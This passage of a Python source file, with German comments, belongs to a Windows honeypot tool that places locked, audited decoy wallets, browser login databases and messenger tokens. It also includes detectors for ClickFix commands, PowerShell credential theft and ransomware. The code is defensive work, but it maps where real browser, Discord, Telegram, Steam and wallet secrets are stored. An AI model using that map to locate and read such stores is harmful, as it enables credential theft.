    if name in NEVER_FREEZE and os.path.dirname(p) in SYSTEM_DIRS:
        return "alert"
    if name not in SCRIPT_HOSTS and is_signed(process_path):
        return "signed"  # verifizierte App (Roblox, Discord, Steam ...): nur warnen
    return "freeze"


def bait_specs(appdata, localappdata, desktop, documents=None):
    """(Dateipfad, Wurzelordner der nur von uns angelegt wird oder None, Inhalt in Bytes)"""
    rnd = os.urandom
    specs = [
        (os.path.join(appdata, "Electrum", "wallets", "default_wallet"), os.path.join(appdata, "Electrum"),
         json.dumps({"wallet_type": "standard", "seed_version": 52, "use_encryption": True,
                     "keystore": {"type": "bip32", "xpub": "zpub6r" + rnd(40).hex()}}).encode()),
        (os.path.join(appdata, "Exodus", "exodus.wallet", "seed.seco"), os.path.join(appdata, "Exodus"),
         b"SECO" + rnd(1020)),
        (os.path.join(appdata, "Bitcoin", "wallet.dat"), os.path.join(appdata, "Bitcoin"),
         b"\x00\x00\x00\x00\x01\x00\x00\x00" + rnd(4088)),
        (os.path.join(localappdata, "Chromium", "User Data", "Default", "Login Data"),
         os.path.join(localappdata, "Chromium"), b"SQLite format 3\x00" + rnd(8176)),
        # weitere typische Ziele von Infostealern (jeweils nur, wenn das echte Programm nicht installiert ist)
        (os.path.join(localappdata, "BraveSoftware", "Brave-Browser", "User Data", "Default", "Login Data"),
         os.path.join(localappdata, "BraveSoftware"), b"SQLite format 3\x00" + rnd(8176)),
        (os.path.join(appdata, "Opera Software", "Opera Stable", "Login Data"),
         os.path.join(appdata, "Opera Software"), b"SQLite format 3\x00" + rnd(8176)),
        (os.path.join(localappdata, "Yandex", "YandexBrowser", "User Data", "Default", "Ya Passman Data"),
         os.path.join(localappdata, "Yandex"), b"SQLite format 3\x00" + rnd(8176)),
        (os.path.join(appdata, "discord", "Local Storage", "leveldb", "000005.ldb"),
         os.path.join(appdata, "discord"), b"_https://discord.com\x00\x01token\"" + rnd(24).hex().encode() + b"\""),
        (os.path.join(appdata, "Telegram Desktop", "tdata", "key_datas"),
         os.path.join(appdata, "Telegram Desktop"), b"TDF$" + rnd(508)),
        (os.path.join(appdata, "atomic", "Local Storage", "leveldb", "000003.log"),
         os.path.join(appdata, "atomic"), rnd(2048)),
        (os.path.join(appdata, "Ethereum", "keystore", "UTC--2024-03-11T09-14-55.123Z--8f3a91c2d7e04b5a6c1e9d02f4b7a83c55e1d9a0"),
         os.path.join(appdata, "Ethereum"),
         json.dumps({"version": 3, "crypto": {"cipher": "aes-128-ctr", "ciphertext": rnd(32).hex()}}).encode()),
        (os.path.join(appdata, "FileZilla", "sitemanager.xml"), os.path.join(appdata, "FileZilla"),
         b'<?xml version="1.0"?><FileZilla3><Servers><Server><Host>ftp.mustermann-webspace.de</Host>'
         b'<User>admin</User><Pass encoding="base64">U29tbWVyMjAyNCE=</Pass></Server></Servers></FileZilla3>'),
    ]
    # OneDrive wuerde die Datei synchronisieren (= lesen) und dabei eingefroren werden.
    if desktop and "onedrive" not in desktop.lower():
        specs[:0] = [(os.path.join(desktop, BAIT_KINDS[k][0]), None, BAIT_KINDS[k][1]())
                     for k in ("passwords", "codes", "seed")]
    # Ransomware-Koeder: "!" sortiert vor alle Buchstaben -> Verschluesseler trifft sie meist zuerst.
    # Keine Bilder/PDFs: Explorer liest fuer Vorschaubilder deren Inhalt und wuerde Alarm ausloesen.
    if documents and "onedrive" not in documents.lower():
        specs += [(os.path.join(documents, BAIT_KINDS[k][0]), None, BAIT_KINDS[k][1]()) for k in ("bank", "keepass")]
    return specs


def clickfix_match(image, parent, cmdline):
    """Vom Explorer/Ausfuehren-Dialog gestartetes Skript-Programm mit Download- oder Tarn-Befehl?"""
    return (os.path.basename((parent or "").lower()) == "explorer.exe"
            and os.path.basename((image or "").lower()) in CLICKFIX_HOSTS
            and CLICKFIX_RE.search(cmdline or "") is not None)


def ps_stealer_match(text):
    """PowerShell-Skript greift Passwort-/Cookie-Speicher an UND sendet etwas ins Internet?"""
    t = (text or "").lower()
    return any(m in t for m in PS_CRED) and any(m in t for m in PS_EXFIL)


def store_hit(obj, stores):
    """Pfad aus dem Ereignis -> Name des echten Passwort-Speichers oder None. stores: [(pfad_klein, name)]"""
    o = (obj or "").lower()
    return next((name for p, name in stores if o == p or o.startswith(p + "\\")), None)


def full_scan_due(last, now, days=30):
    """Letzter Defender-Vollscan nie oder vor mehr als `days` Tagen?"""
    return last is None or now - last > datetime.timedelta(days=days)


def slot_entries(val):
    """Userinit/Shell (Komma-Liste) oder LSA-Pakete (Mehrfach-Text) -> einzelne Ziele; LSA ohne Endung -> .dll."""
    parts = val if isinstance(val, list) else str(val).split(",")
    out = []
    for p in parts:
        p = p.strip().strip('"').strip()
        if p:
            out.append(p + ".dll" if isinstance(val, list) and not os.path.splitext(p)[1] else p)
    return out


def to_open_path(object_name):
    """Pfad aus dem Ereignis -> oeffenbarer Pfad (Schattenkopien kommen als \\Device\\...)."""
    if object_name.startswith("\\Device\\"):
        return "\\\\?\\GLOBALROOT" + object_name
    return object_name


# ---------------------------------------------------------------- Windows-Teil

def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def load_state():
    try:
        with open(STATE, encoding="utf-8") as f:
            return json.load(f)
    except (OSError, ValueError):
        return []


def save_state(state):
    save_json(STATE, state)


def secure_data_dir():
    """Datenordner: nur Admins/SYSTEM duerfen schreiben, Benutzer nur lesen. Alte Daten uebernehmen.
    Erst Besitz uebernehmen, dann Rechte neu setzen: so klappt es auch, wenn Ordner oder Dateien
    verbogene Rechte haben (frueherer Fehler: 'Permission denied' bei baits.json)."""
    import win32security, ntsecuritycon as con
    enable_security_privilege()
    os.makedirs(APP_DIR, exist_ok=True)
    _, admins, system = _sids()

    def reset(path, is_dir):
        flags = (con.OBJECT_INHERIT_ACE | con.CONTAINER_INHERIT_ACE) if is_dir else 0
        dacl = win32security.ACL()
        # Nutzer bekommen KEIN Leserecht: sonst liest ein Dieb baits.json und meidet gezielt die Koeder.
        for sid, mask in ((admins, con.FILE_ALL_ACCESS), (system, con.FILE_ALL_ACCESS)):
            dacl.AddAccessAllowedAceEx(win32security.ACL_REVISION_DS, flags, mask, sid)
        # 1. Besitzer (TakeOwnership-Recht genuegt), 2. Rechte (Besitzer darf sie immer aendern)
        win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                           win32security.OWNER_SECURITY_INFORMATION, admins, None, None, None)
        win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                           win32security.DACL_SECURITY_INFORMATION
                                           | win32security.PROTECTED_DACL_SECURITY_INFORMATION,
                                           None, None, dacl, None)

    # Hat ein Nicht-Admin den Ordner vor dem ersten Start angelegt, koennte er Rechte/Allowlist/Koeder
    # vergiftet haben. Gehoert er nicht Administratoren, Inhalt verwerfen statt uebernehmen.
    try:
        owner = win32security.GetNamedSecurityInfo(
            APP_DIR, win32security.SE_FILE_OBJECT,
            win32security.OWNER_SECURITY_INFORMATION).GetSecurityDescriptorOwner()
    except Exception:
        owner = None
    if owner is not None and owner not in (admins, system):
        log("Datenordner gehoerte nicht Administratoren - Inhalt wird verworfen (moegliche Vorab-Manipulation)")
        for name in os.listdir(APP_DIR):
            q = os.path.join(APP_DIR, name)
            try:
                win32security.SetNamedSecurityInfo(q, win32security.SE_FILE_OBJECT,
                                                   win32security.OWNER_SECURITY_INFORMATION, admins, None, None, None)
                shutil.rmtree(q) if os.path.isdir(q) and not is_reparse(q) else os.remove(q)
            except OSError:
                pass
    reset(APP_DIR, True)
    for name in os.listdir(APP_DIR):
        reset(os.path.join(APP_DIR, name), os.path.isdir(os.path.join(APP_DIR, name)))
    # Alter Datenordner im Benutzerprofil: nicht uebernehmen (dort schreibt jeder), nur loeschen.
    shutil.rmtree(OLD_APP_DIR, ignore_errors=True)


def install_program():
    """Laeuft die .exe noch nicht aus Program Files: dorthin kopieren (nur Admins duerfen dort schreiben)."""
    if not getattr(sys, "frozen", False):
        return
    src = os.path.dirname(sys.executable)
    if os.path.normcase(src) != os.path.normcase(PROGRAM_DIR):
        shutil.copytree(src, PROGRAM_DIR, dirs_exist_ok=True)


def task_exists():
    return subprocess.run([sysexe("schtasks.exe"), "/query", "/tn", "BaitGuard"], capture_output=True,
                          creationflags=subprocess.CREATE_NO_WINDOW).returncode == 0


def set_audit(enable):
    # Erfolg UND Fehlschlag: die Koeder sind gesperrt, Angriffe kommen also als "verweigert" an
    state = "enable" if enable else "disable"
    OWN_AUDIT_CHANGES.append(datetime.datetime.now(datetime.timezone.utc))
    del OWN_AUDIT_CHANGES[:-20]
    subprocess.run([sysexe("auditpol.exe"), "/set", f"/subcategory:{FILE_SYSTEM_AUDIT}", f"/success:{state}",
                    f"/failure:{state}"],
                   check=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
    # "Handleaenderung: Fehler" - damit verweigerte Zugriffe (4656) sicher protokolliert werden
    subprocess.run([sysexe("auditpol.exe"), "/set", "/subcategory:{0CCE9223-69AE-11D9-BED3-505054503030}",
                    f"/failure:{state}"],
                   check=True, capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)


def running_in_app_package():
    """Aus einer Store-/MSIX-App gestartet (z. B. der Claude-App)? Dann leitet Windows AppData
    in den App-Ordner um: Koeder landen am falschen Ort und Sysmon & Co. scheitern.
    GetCurrentPackageFullName erkennt das nicht immer, darum direkt testen: Probeordner anlegen
    und schauen, ob er in einem Packages\\...\\LocalCache auftaucht."""
    import glob
    name = "baitguard_probe_" + os.urandom(4).hex()
    probe = os.path.join(os.environ["APPDATA"], name)
    try:
        os.makedirs(probe)
    except OSError:
        return False
    try:
        pattern = os.path.join(os.environ["LOCALAPPDATA"], "Packages", "*", "LocalCache", "Roaming", name)
        return bool(glob.glob(pattern))
    finally:
        os.rmdir(probe)


class _AuditPolicy(ctypes.Structure):
    _fields_ = [("sub", _GUID), ("info", ctypes.c_ulong), ("cat", _GUID)]


def audit_enabled():
    """Ist 'Dateisystem: Erfolg und Fehler' noch aktiv? Unklar -> True (kein Fehlalarm)."""
    guid = _GUID(0x0CCE921D, 0x69AE, 0x11D9, (ctypes.c_ubyte * 8)(0xBE, 0xD3, 0x50, 0x50, 0x54, 0x50, 0x30, 0x30))
    pol = ctypes.POINTER(_AuditPolicy)()
    adv = ctypes.windll.advapi32
    if not adv.AuditQuerySystemPolicy(ctypes.byref(guid), 1, ctypes.byref(pol)):
        return True
    try:
        return pol[0].info & 3 == 3
    finally:
        adv.AuditFree(pol)


def enable_security_privilege():
    """SACL setzen (Security), Besitzer setzen und gesperrte Dateien wieder freigeben (Restore/TakeOwnership)."""
    import win32api, win32security, ntsecuritycon as con
    tok = win32security.OpenProcessToken(win32api.GetCurrentProcess(),
                                         con.TOKEN_ADJUST_PRIVILEGES | con.TOKEN_QUERY)
    privs = [(win32security.LookupPrivilegeValue(None, n), con.SE_PRIVILEGE_ENABLED)
             for n in (win32security.SE_SECURITY_NAME, win32security.SE_RESTORE_NAME,
                       win32security.SE_TAKE_OWNERSHIP_NAME)]
    win32security.AdjustTokenPrivileges(tok, False, privs)


def _sids():
    import win32security
    return [win32security.CreateWellKnownSid(k) for k in
            (win32security.WinWorldSid, win32security.WinBuiltinAdministratorsSid, win32security.WinLocalSystemSid)]


def deny_mask(is_dir):
    # Datei: niemand darf lesen/schreiben/loeschen -> auch bei 1 s Verzoegerung wird nichts gestohlen.
    # Ordner: niemand darf ihn oder etwas darin loeschen/verschieben.
    return (DELETE | DELETE_CHILD) if is_dir else (READ_DATA | WRITE_DATA | APPEND_DATA | DELETE)


def protect(path, is_dir):
    """Sperrt den Koeder und setzt die Ueberwachung (SACL) fuer Erfolg und Fehlschlag.
    Besitzer = Administratoren: Malware ohne Admin-Rechte kann die Sperre nicht wieder aufheben."""
    import win32security, ntsecuritycon as con
    everyone, admins, system = _sids()
    dacl = win32security.ACL()
    dacl.AddAccessDeniedAce(win32security.ACL_REVISION, deny_mask(is_dir), everyone)
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, con.FILE_ALL_ACCESS, admins)
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, con.FILE_ALL_ACCESS, system)
    look = con.FILE_READ_ATTRIBUTES | con.FILE_READ_EA | con.READ_CONTROL | con.SYNCHRONIZE
    if is_dir:
        look |= con.FILE_LIST_DIRECTORY | con.FILE_TRAVERSE
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, look, everyone)  # Datei bleibt sichtbar
    sacl = win32security.ACL()
    sacl.AddAuditAccessAce(win32security.ACL_REVISION, DIR_AUDIT if is_dir else FILE_AUDIT, everyone, True, True)
    info = (win32security.OWNER_SECURITY_INFORMATION | win32security.DACL_SECURITY_INFORMATION
            | win32security.PROTECTED_DACL_SECURITY_INFORMATION | win32security.SACL_SECURITY_INFORMATION)
    win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, info, admins, None, dacl, sacl)


def is_protected(path, is_dir):
    """Sind Sperre und Ueberwachung noch da? (Nur ein Admin koennte sie entfernt haben.)"""
    import win32security
    everyone = _sids()[0]
    sd = win32security.GetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                            win32security.DACL_SECURITY_INFORMATION
                                            | win32security.SACL_SECURITY_INFORMATION)
    sacl, dacl = sd.GetSecurityDescriptorSacl(), sd.GetSecurityDescriptorDacl()
    if sacl is None or sacl.GetAceCount() == 0 or dacl is None:
        return False
    need = deny_mask(is_dir)
    for i in range(dacl.GetAceCount()):
        (ace_type, _flags), mask, sid = dacl.GetAce(i)
        if ace_type == win32security.ACCESS_DENIED_ACE_TYPE and sid == everyone and (mask & need) == need:
            return True
    return False


def unlock(path):
    """Sperre aufheben (nur fuer 'Koeder entfernen')."""
    import win32security, ntsecuritycon as con
    _, admins, _ = _sids()
    dacl = win32security.ACL()
    dacl.AddAccessAllowedAce(win32security.ACL_REVISION, con.FILE_ALL_ACCESS, admins)
    win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                       win32security.OWNER_SECURITY_INFORMATION
                                       | win32security.DACL_SECURITY_INFORMATION
                                       | win32security.PROTECTED_DACL_SECURITY_INFORMATION,
                                       admins, None, dacl, None)


def _store_ace(sacl):
    """Index unseres Lese-Audit-Eintrags (Jeder, READ_DATA, nicht geerbt) in der SACL, sonst None."""
    import win32security
    everyone = _sids()[0]
    for i in range(sacl.GetAceCount() if sacl else 0):
        (ace_type, flags), mask, sid = sacl.GetAce(i)
        if (ace_type == win32security.SYSTEM_AUDIT_ACE_TYPE and sid == everyone and mask == READ_DATA
                and not flags & 0x10):  # INHERITED_ACE (fehlt in ntsecuritycon)
            return i
    return None


def audit_store(path, is_dir):
    """Echter Speicher: NUR mitschreiben, wer liest (SACL). Nie sperren - Browser/Discord muessen ihn weiter lesen."""
    import win32security, ntsecuritycon as con
    sd = win32security.GetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION)
    sacl = sd.GetSecurityDescriptorSacl()
    if _store_ace(sacl) is not None:
        return  # nur bei Bedarf setzen: jedes Setzen erzeugt Ereignis 4907
    sacl = sacl or win32security.ACL()
    # Ordner: nur fuer die Dateien darin (Auflisten des Ordners selbst waere READ_DATA = Ereignis-Flut)
    flags = (con.OBJECT_INHERIT_ACE | con.INHERIT_ONLY_ACE) if is_dir else 0
    sacl.AddAuditAccessAceEx(win32security.ACL_REVISION_DS, flags, READ_DATA, _sids()[0], True, False)
    win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION,
                                       None, None, None, sacl)


def unaudit_store(path):
    import win32security
    sd = win32security.GetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT, win32security.SACL_SECURITY_INFORMATION)
    sacl = sd.GetSecurityDescriptorSacl()
    i = _store_ace(sacl)
    if i is not None:
        sacl.DeleteAce(i)
        win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                           win32security.SACL_SECURITY_INFORMATION, None, None, None, sacl)


def real_stores(appdata, local, baits, progs):
    """Passwort-/Cookie-Speicher wirklich installierter Programme: [(Pfad, Ordner?, Name)], ohne Koeder-Pfade.
    baits: kleingeschriebene Koeder-Pfade und -Wurzeln, progs: Program-Files-Ordner."""
    import glob

    def installed(rel):
        return any(os.path.isfile(os.path.join(d, rel)) for d in list(progs) + [local])

    out = []
    for name, data, exe in (("Chrome", ("Google", "Chrome"), "Google\\Chrome\\Application\\chrome.exe"),
                            ("Edge", ("Microsoft", "Edge"), "Microsoft\\Edge\\Application\\msedge.exe"),
                            ("Brave", ("BraveSoftware", "Brave-Browser"), "BraveSoftware\\Brave-Browser\\Application\\brave.exe")):
        if not installed(exe):
            continue
        data = os.path.join(local, *data, "User Data")
        out.append((os.path.join(data, "Local State"), False, name))
        try:
            profiles = [p for p in os.listdir(data) if p == "Default" or p.startswith("Profile ")]
        except OSError:
            profiles = []
        out += [(os.path.join(data, p, f), False, name) for p in profiles
                for f in ("Login Data", "Web Data", "Network\\Cookies")]
    if os.path.isfile(os.path.join(local, "Discord", "Update.exe")):
        out.append((os.path.join(appdata, "discord", "Local Storage", "leveldb"), True, "Discord"))
    if os.path.isfile(os.path.join(appdata, "Telegram Desktop", "Telegram.exe")):
        out.append((os.path.join(appdata, "Telegram Desktop", "tdata"), True, "Telegram"))
    out.append((os.path.join(local, "Roblox", "LocalStorage", "RobloxCookies.dat"), False, "Roblox"))
    mc = os.path.join(appdata, ".minecraft")
    out += [(p, False, "Minecraft") for pat in ("launcher_accounts*.json", "launcher_msa_credentials*.bin")
            for p in glob.glob(os.path.join(glob.escape(mc), pat))]
    for d in progs:
        steam = os.path.join(d, "Steam")
        if os.path.isfile(os.path.join(steam, "steam.exe")):
            out += [(p, False, "Steam") for p in [os.path.join(steam, "config", "config.vdf")]
                    + glob.glob(os.path.join(glob.escape(steam), "ssfn*"))]

    def is_bait(p):
        p = p.lower()
        return any(p == b or p.startswith(b + "\\") or b.startswith(p + "\\") for b in baits)

    return [(p, d, n) for p, d, n in out if (os.path.isdir(p) if d else os.path.isfile(p)) and not is_bait(p)]


def audit_real_stores(watcher):
    """Lese-Ueberwachung auf echte Speicher setzen (fehlende nachsetzen) und dem Watcher mitteilen."""
    stores = real_stores(os.environ["APPDATA"], os.environ["LOCALAPPDATA"], watcher.paths, PROGRAM_DIRS)
    old = set(load_json(STORES, []))
    done = set(old)
    for path, is_dir, _ in stores:
        try:
            audit_store(path, is_dir)
            done.add(path)
        except Exception as e:
            if path not in STORE_ERRORS:  # nicht alle 15 s ins Protokoll
                STORE_ERRORS.add(path)
                log(f"Ueberwachung fuer {path} nicht moeglich: {e!r}")
    if done != old:
        save_json(STORES, sorted(done))
    watcher.stores = [(p.lower(), name) for p, _, name in stores]


def bait_dirs(path, root):
    """Alle von uns angelegten Ordner zwischen Koeder und Wurzelordner."""
    if not root:
        return []
    dirs, d = [], os.path.dirname(path)
    while len(d) > len(root) and os.path.normcase(d).startswith(os.path.normcase(root)):
        dirs.append(d)
        d = os.path.dirname(d)
    return dirs + [root]


def file_ident(path):
    """(Datei-ID, Groesse) - bleibt beim Verschieben, Hardlink und in Schattenkopien gleich.
    Oeffnet ohne Lese-Recht, loest also selbst keinen Alarm aus."""
    import win32file
    try:
        h = win32file.CreateFile(to_open_path(path), 0, 7, None, win32file.OPEN_EXISTING,
                                 win32file.FILE_FLAG_BACKUP_SEMANTICS, None)
    except Exception:
        return None
    try:
        info = win32file.GetFileInformationByHandle(h)
    finally:
        h.Close()
    # info: attrs, ctime, atime, mtime, volserial, sizeHigh, sizeLow, links, idxHigh, idxLow
    return (info[8] << 32) | info[9], (info[5] << 32) | info[6]


def is_reparse(path):
    """Junction/Symlink? Malware koennte einen Koeder-Ordner durch eine Junction nach C:\\Windows
    ersetzen, damit BaitGuard (mit Admin-Rechten) dort Dateien anlegt oder Rechte aendert."""
    attrs = ctypes.windll.kernel32.GetFileAttributesW(path) & 0xFFFFFFFF  # ctypes liefert -1 statt 0xFFFFFFFF
    return attrs != 0xFFFFFFFF and bool(attrs & 0x400)


def bait_chain(path, root):
    """Alle Pfade, die BaitGuard anfasst: Wurzelordner .. Koeder. Ohne Wurzel: Datei, Ordner und alle
    Ordner darueber bis zum Benutzerordner (eine Junction dort koennte nach C:\\Windows umlenken)."""
    if root:
        return [path] + bait_dirs(path, root)
    chain, d = [path, os.path.dirname(path)], os.path.dirname(os.path.dirname(path))
    while in_profile(d):
        chain.append(d)
        d = os.path.dirname(d)
    return chain


def install_baits():
    """Legt fehlende Koeder (neu) aus und setzt die Ueberwachung. Idempotent, laeuft alle 15 s.
    Rueckgabe: (state, Liste von (Objekt, Text, Alarm?) die ein Angreifer verursacht haben koennte)."""
    from win32com.shell import shell, shellcon
    problems = []
    if not audit_enabled():  # nur bei Bedarf setzen: jedes Setzen erzeugt Ereignis 4719
        problems.append(("Windows-Dateiueberwachung", "war ausgeschaltet - wieder eingeschaltet", True))
        set_audit(True)
    enable_security_privilege()
    desktop = shell.SHGetFolderPath(0, shellcon.CSIDL_DESKTOPDIRECTORY, None, 0)
    documents = shell.SHGetFolderPath(0, shellcon.CSIDL_PERSONAL, None, 0)
    specs = bait_specs(os.environ["APPDATA"], os.environ["LOCALAPPDATA"], desktop, documents)
    specs += [(c["path"], None, BAIT_KINDS[c["kind"]][1]()) for c in custom_baits()]
    contents = {p: c for p, _, c in specs}
    valid = {p: r for p, r, _ in specs}
    # nur Eintraege, die zu unseren Koedern gehoeren (baits.json koennte von frueher manipuliert sein)
    state = [s for s in load_state() if s.get("path") in valid and s.get("root") == valid[s["path"]]]
    retired = set(load_json(RETIRED, []))
    known = {s["path"] for s in state}
    for path, root, _ in specs:
        # Nie in Ordner echter Programme schreiben: nur anlegen, wenn es den Ordner noch nicht gibt.
        # Ordner fehlt -> neu anlegen; enthaelt er nur unseren Koeder (Liste verloren) -> wieder uebernehmen
        orphan = root and os.path.isfile(path) and not real_app_moved_in(path, root)
        if path not in known and path not in retired and (not os.path.exists(root or path) or orphan):
            state.append({"path": path, "root": root, "ids": []})
    keep = []
    custom_paths = {c["path"] for c in custom_baits()}
    for s in state:
        try:
            _install_one(s, contents, keep, problems, retired, custom_paths)
        except Exception as e:
            if s not in keep:  # Eintrag behalten: naechster Durchlauf versucht es erneut
                keep.append(s)
            log(f"Koeder {s['path']} nicht ausgelegt: {e!r}")
    save_state(keep)
    return keep, problems


def _install_one(s, contents, keep, problems, retired, custom_paths):
    path, root, ids = s["path"], s.get("root"), s.setdefault("ids", [])
    if not root and path in custom_paths and not os.path.isdir(os.path.dirname(path)):
        # Benutzer hat den Ordner umbenannt/geloescht: nicht wieder anlegen (kein Fehlalarm)
        save_json(CUSTOM, [c for c in custom_baits() if c["path"] != path])
        problems.append((path, "Ordner des eigenen Koeders gibt es nicht mehr - Koeder aus der Liste genommen", False))
        return
    if any(is_reparse(x) for x in bait_chain(path, root)):
        problems.append((path, "Koeder-Ordner wurde durch eine Verknuepfung (Junction) ersetzt - "
                               "Angriff? Koeder wird nicht mehr angefasst", True))
        return
    if root and real_app_moved_in(path, root):
        # echtes Programm (z. B. Discord) wurde installiert: Koeder raeumen, sonst stoeren wir es
        remove_bait(path, root)
        retired.add(path)
        save_json(RETIRED, sorted(retired))
        problems.append((root, "gehoert jetzt einem echten Programm - Koeder dort entfernt", False))
        return
    keep.append(s)
    if not os.path.exists(path):
        if ids:
            problems.append((path, "Koeder fehlte (verschoben/geloescht) - neu ausgelegt, "
                                   "das Original wird weiter an seiner Datei-ID erkannt", True))
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as f:
            f.write(contents.get(path) or os.urandom(2048))
        ctypes.windll.kernel32.SetFileAttributesW(path, 0x2000)  # NOT_CONTENT_INDEXED
    # nur bei Bedarf neu setzen: jedes Setzen erzeugt Eintraege im Sicherheitsprotokoll
    if not is_protected(path, False):
        if ids and os.path.exists(path):
            problems.append((path, "Sperre/Ueberwachung des Koeders war entfernt - wieder gesetzt", True))
        protect(path, False)
    for d in bait_dirs(path, root):
        if os.path.isdir(d) and not is_protected(d, True):
            protect(d, True)
    fid = file_ident(path)
    if fid and list(fid) not in ids:
        ids.append(list(fid))


def real_app_moved_in(path, root):
    """Liegt im Wurzelordner mehr als unsere Koeder-Kette? Dann hat ein echtes Programm ihn uebernommen."""
    try:
        names = {n.lower() for n in os.listdir(root)}
    except OSError:
        return False
    ours = os.path.relpath(path, root).split(os.sep)[0].lower()
    return bool(names - {ours})


def remove_bait(path, root):
    """Nur die Koeder-Datei loeschen und danach nur LEERE Ordner (nie fremde Daten)."""
    if any(is_reparse(x) for x in bait_chain(path, root)):
        return
    for d in bait_dirs(path, root):
        if os.path.isdir(d):
            unlock(d)
    if os.path.exists(path):
        unlock(path)
        os.remove(path)
    for d in bait_dirs(path, root):  # von innen nach aussen
        try:
            os.rmdir(d)
        except OSError:
            pass  # nicht leer: gehoert (auch) einem echten Programm


def load_json(path, default):
    try:
        with open(path, encoding="utf-8") as f:
            return json.load(f)
    except (OSError, ValueError):
        return default


WRITTEN = {}  # Pfad -> zuletzt von BaitGuard selbst geschriebener Inhalt (Erkennung fremder Aenderungen)


def save_json(path, data):
    """Erst in .tmp schreiben, dann ersetzen: Stromausfall mitten im Schreiben laesst die alte Datei heil."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    text = json.dumps(data, indent=1)
    with open(path + ".tmp", "w", encoding="utf-8") as f:
        f.write(text)
    os.replace(path + ".tmp", path)
    WRITTEN[path] = text


def check_foreign_edits(paths):
    """Einstellungen/Erlaubt-Liste darf nur BaitGuard aendern. Aendert ein Admin-Programm sie (z. B. Schutz aus,
    sich selbst "immer erlauben"), wird der letzte eigene Stand zurueckgeschrieben. Liefert die betroffenen Namen."""
    changed = []
    for path in paths:
        try:
            with open(path, encoding="utf-8") as f:
                now = f.read()
        except OSError:
            now = None
        if path not in WRITTEN:  # erster Durchlauf: Stand beim Start gilt als echt
            WRITTEN[path] = now
        elif now != WRITTEN[path]:
            if WRITTEN[path] is None:
                os.remove(path)
            else:
                with open(path + ".tmp", "w", encoding="utf-8") as f:
                    f.write(WRITTEN[path])
                os.replace(path + ".tmp", path)
            changed.append(os.path.basename(path))
    return changed


def ransom_hit(path, eid):
    """Sieht nach Verschluesseln aus? 26 = Dokument geloescht, 11 = neue Datei "name.docx.xyz"."""
    p = (path or "").lower()
    if not any(d in p for d in USER_DIRS):
        return False
    name = os.path.basename(p)
    if eid == 26:
        return name.endswith(DOC_EXT)
    stem, ext = os.path.splitext(name)
    return eid == 11 and stem.endswith(DOC_EXT) and ext not in DOC_EXT + DOWNLOAD_EXT


def version_tuple(v):
    return tuple(int(x) for x in re.findall(r"\d+", v or "")[:3])


EN = [  # Ereignistexte fuer die englische Oberflaeche (laengere Teile zuerst)
    ("wollte die Datei lesen – Windows hat es blockiert, nichts gestohlen",
     "tried to read the file – Windows blocked it, nothing was stolen"),
    ("wollte die Datei ändern – Windows hat es blockiert, die Datei ist unverändert",
     "tried to change the file – Windows blocked it, the file is unchanged"),
    ("wollte die Datei umbenennen, verschieben oder löschen – Windows hat es blockiert, die Datei ist unverändert",
     "tried to rename, move or delete the file – Windows blocked it, the file is unchanged"),
    ("wollte die Zugriffsrechte der Datei ändern – Windows hat es blockiert",
     "tried to change the file's permissions – Windows blocked it"),
    ("hat die Datei umbenannt, verschoben oder gelöscht", "renamed, moved or deleted the file"),
    ("hat die Zugriffsrechte der Datei geändert", "changed the file's permissions"),
    ("hat die Datei gelesen", "read the file"), ("hat die Datei geändert", "changed the file"),
    ("Koeder fehlte (verschoben/geloescht) - neu ausgelegt, das Original wird weiter an seiner Datei-ID erkannt",
     "bait was missing (moved/deleted) - planted again, the original is still recognised by its file ID"),
    ("Koeder-Ordner wurde durch eine Verknuepfung (Junction) ersetzt - Angriff? Koeder wird nicht mehr angefasst",
     "bait folder was replaced by a link (junction) - attack? The bait is no longer touched"),
    ("gehoert jetzt einem echten Programm - Koeder dort entfernt", "now belongs to a real program - bait removed there"),
    ("Sperre/Ueberwachung des Koeders war entfernt - wieder gesetzt", "bait lock/auditing was removed - restored"),
    ("war ausgeschaltet - wieder eingeschaltet", "was turned off - turned back on"),
    ("Versteckter Autostart ueber WMI angelegt: ", "Hidden autostart created via WMI: "),
    ("(WMI-Autostart) ist Schadsoftware - Defender hat sie entfernt", "(WMI autostart) is malware - Defender removed it"),
    (") ist Schadsoftware - Defender hat sie entfernt", ") is malware - Defender removed it"),
    ("(Autostart ", "(autostart "), ("Ereignis-Verbraucher ", "Event consumer "),
    (" - NICHT eingefroren (Skript-Programm). Warst du es nicht: Programm beenden und PC scannen",
     " - NOT frozen (script program). If it wasn't you: kill the program and scan your PC"),
    (" - typischer Versandweg von Datendieben. NICHT eingefroren. Kennst du das Programm nicht: beenden und PC scannen",
     " - a typical exfiltration route of data thieves. NOT frozen. If you don't know the program: kill it and scan your PC"),
    ("kontaktiert ", "contacts "),
    ("hat Schadsoftware gefunden und entfernt - Details in Windows-Sicherheit > Schutzverlauf",
     "found and removed malware - details in Windows Security > Protection history"),
    ("hat Schadsoftware gefunden: ", "found malware: "), ("hat Schadsoftware entfernt/blockiert: ", "removed/blocked malware: "),
    (" NICHT entfernen - PC neu starten und Offline-Scan", " - could not remove it, restart the PC and run an offline scan"),
    ("konnte ", ""),
    ("hat verdaechtiges Verhalten erkannt: ", "detected suspicious behaviour: "),
    ("hat eine verdaechtige Aktion blockiert (Angriffsflaechen-Regel): ", "blocked a suspicious action (attack surface reduction rule): "),
    ("Echtzeitschutz wurde AUSGESCHALTET (wenn du es nicht warst: Angriff!)", "Real-time protection was TURNED OFF (if it wasn't you: attack!)"),
